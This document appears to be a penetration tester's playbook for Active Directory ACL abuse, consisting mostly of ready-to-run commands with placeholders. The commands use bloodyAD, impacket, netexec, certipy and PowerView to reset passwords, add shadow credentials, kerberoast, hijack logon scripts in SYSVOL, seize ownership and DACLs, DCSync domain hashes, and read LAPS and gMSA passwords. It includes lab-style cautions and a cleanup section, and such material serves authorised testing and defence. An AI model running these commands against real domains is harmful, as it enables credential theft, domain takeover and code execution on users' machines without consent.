# AD ACL abuse

## Which right, which move
- [ ] The edge from BloodHound, or my node's Outbound Object Control, with its target as <TargetUser>, <Group> or <Computer>
- [ ] ForceChangePassword on a user: reset its password
- [ ] AddMember or AddSelf on a group: add myself
- [ ] GenericWrite on a user: shadow credentials, or a targeted roast
- [ ] GenericWrite or GenericAll on a computer: resource-based constrained delegation, :Pb delegation
- [ ] GenericAll: any of the above
- [ ] WriteOwner: take ownership, then WriteDacl
- [ ] WriteDacl: grant myself GenericAll, or DCSync on the domain itself
- [ ] ReadLAPSPassword or ReadGMSAPassword: read the password
- [ ] What I change, noted for the clean up at the end
At the pwn-broker prompt: tool install bloodyad, tool install netexec and tool install impacket.
bloodyAD takes an NT hash as -p ':<Hash>'.
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' get writable --detail

## ForceChangePassword
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' set password '<TargetUser>' 'Pwned123!'
net rpc password '<TargetUser>' 'Pwned123!' -U '<Domain>/<Username>%<Password>' -S <DCIP>
nxc smb <DCIP> -u '<TargetUser>' -p 'Pwned123!'
- [ ] The real user is locked out by this: on a real test, ask first, and prefer shadow credentials

## Shadow credentials, with GenericWrite
At the pwn-broker prompt first: tool install certipy, and tool install targetedkerberoast for the roast below.
The account's NT hash, with no reset and no cracking. certipy adds a key, logs in with it, and takes it off again.
certipy shadow auto -u '<Username>@<Domain>' -p '<Password>' -dc-ip <DCIP> -account '<TargetUser>'
- [ ] Needs a DC on Server 2016 or later with a certificate for PKINIT, so a CA in the domain
- [ ] KDC_ERR_PADATA_TYPE_NOSUPP: no PKINIT, so a targeted roast instead
targetedKerberoast -d <Domain> -u '<Username>' -p '<Password>' --dc-ip <DCIP> --request-user '<TargetUser>' -o targeted.txt
- [ ] The hash cracked as in :Pb kerberoasting, or pre-authentication turned off as in :Pb asrep

## Logon scripts: Script-Path on a user
- [ ] WriteProperty on Script-Path, or suitable GenericWrite, on <TargetUser>; a suitable subsequent user logon executes the script
- [ ] A writable script location readable by that user; a relative path resolves below the domain's NETLOGON scripts folder
From a Windows shell with the ActiveDirectory module:
Get-ADUser -Identity '<TargetUser>' -Properties ScriptPath | Select-Object SamAccountName,ScriptPath
Get-ADUser -Identity '<TargetUser>' -Properties ScriptPath | Export-Clixml .\scriptpath-before.xml
New-Item -ItemType Directory -Path '\\<DCHost>\SYSVOL\<Domain>\scripts\THE-FOLDER' -Force
Copy-Item -LiteralPath .\THE-SCRIPT.bat -Destination '\\<DCHost>\SYSVOL\<Domain>\scripts\THE-FOLDER\THE-SCRIPT.bat'
Set-ADUser -Identity '<TargetUser>' -ScriptPath 'THE-FOLDER\THE-SCRIPT.bat'
Get-ADUser -Identity '<TargetUser>' -Properties ScriptPath | Select-Object SamAccountName,ScriptPath
- [ ] A harmless marker first where possible; execution needs a real logon by <TargetUser>, not a directory write or gpupdate
- [ ] An absolute local or UNC ScriptPath is also valid when that exact location is writable and the logging-on user can read it
- [ ] Nothing runs: check the saved attribute, script syntax, NETLOGON path, share and NTFS permissions, and whether the account actually logged on
- [ ] A GPO logon or PowerShell script configured in a GPO is a different primitive: :Pb gpo-abuse

## Logon scripts: overwrite an existing NETLOGON or SYSVOL file
- [ ] An existing ScriptPath or startup script already references the file; changing its bytes needs no user-attribute write
- [ ] The original bytes saved before replacement, and the original functionality retained where practical
Copy-Item -LiteralPath '\\<DCHost>\SYSVOL\<Domain>\scripts\THE-SCRIPT.bat' -Destination .\THE-SCRIPT.bat.original
Copy-Item -LiteralPath .\THE-SCRIPT.bat -Destination '\\<DCHost>\SYSVOL\<Domain>\scripts\THE-SCRIPT.bat'
- [ ] For a script in a subfolder, preserve its actual path relative to scripts; confirm the reference before replacing it
- [ ] Wait for the affected user's next suitable logon; other users may execute the same shared script
- [ ] Detection: ScriptPath changes, new SYSVOL files, changed script hashes and unexpected logon processes are all observable

## AddMember or AddSelf on a group
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' add groupMember '<Group>' '<Username>'
net rpc group addmem '<Group>' '<Username>' -U '<Domain>/<Username>%<Password>' -S <DCIP>
net rpc group members '<Group>' -U '<Domain>/<Username>%<Password>' -S <DCIP>
- [ ] Groups are read at logon: a new shell or a new ticket before the group's rights apply

## WriteOwner
Note the owner first, to put it back.
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' get object '<Group>' --attr nTSecurityDescriptor --resolve-sd
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' set owner '<Group>' '<Username>'
impacket-owneredit -action write -new-owner '<Username>' -target '<Group>' '<Domain>/<Username>:<Password>' -dc-ip <DCIP>
- [ ] As owner I may change its DACL: WriteDacl next

## WriteDacl
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' add genericAll '<Group>' '<Username>'
impacket-dacledit -action write -rights FullControl -principal '<Username>' -target '<Group>' '<Domain>/<Username>:<Password>' -dc-ip <DCIP>
- [ ] The same for a user or a computer: its name in place of <Group>
On the domain object itself, DCSync:
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' add dcsync '<Username>'
impacket-secretsdump '<Domain>/<Username>:<Password>@<DCIP>' -just-dc-ntlm
- [ ] The krbtgt hash from the dump forged into a golden ticket, for persistence: :Pb golden-silver

## LAPS and gMSA
nxc ldap <DCIP> -u '<Username>' -p '<Password>' -M laps
nxc ldap <DCIP> -u '<Username>' -p '<Password>' --gmsa
- [ ] A LAPS password is the local Administrator's: nxc smb <TargetIP> -u Administrator -p 'THE-LAPS-PASSWORD' --local-auth
- [ ] A gMSA hash works as the account's NT hash, with the name ending in $: :Pb smb, where this credential works

## From a Windows shell
With PowerView loaded, as in :Pb domain-enum:
Set-DomainUserPassword -Identity '<TargetUser>' -AccountPassword (ConvertTo-SecureString 'Pwned123!' -AsPlainText -Force)
Add-DomainGroupMember -Identity '<Group>' -Members '<Username>'
Set-DomainObjectOwner -Identity '<Group>' -OwnerIdentity '<Username>'
Add-DomainObjectAcl -TargetIdentity '<Group>' -PrincipalIdentity '<Username>' -Rights All
- [ ] Not running as the user who holds the right: -Credential with a PSCredential for it

## Clean up
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' remove groupMember '<Group>' '<Username>'
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' remove genericAll '<Group>' '<Username>'
bloodyAD --host <DCIP> -d <Domain> -u '<Username>' -p '<Password>' remove dcsync '<Username>'
- [ ] ScriptPath restored to its saved value, including an empty value; clearing it alone does not remove an uploaded script
$before = Import-Clixml .\scriptpath-before.xml
Set-ADUser -Identity '<TargetUser>' -ScriptPath $before.ScriptPath
- [ ] An overwritten script restored from its original bytes; a new script I added removed
Copy-Item -LiteralPath .\THE-SCRIPT.bat.original -Destination '\\<DCHost>\SYSVOL\<Domain>\scripts\THE-SCRIPT.bat'
Remove-Item -LiteralPath '\\<DCHost>\SYSVOL\<Domain>\scripts\THE-FOLDER\THE-SCRIPT.bat' -Force
- [ ] The owner set back to the one I noted
- [ ] Every password reset listed for the report: the old one cannot be restored
- [ ] BloodHound collected again, the new accounts marked Owned, and the paths read again
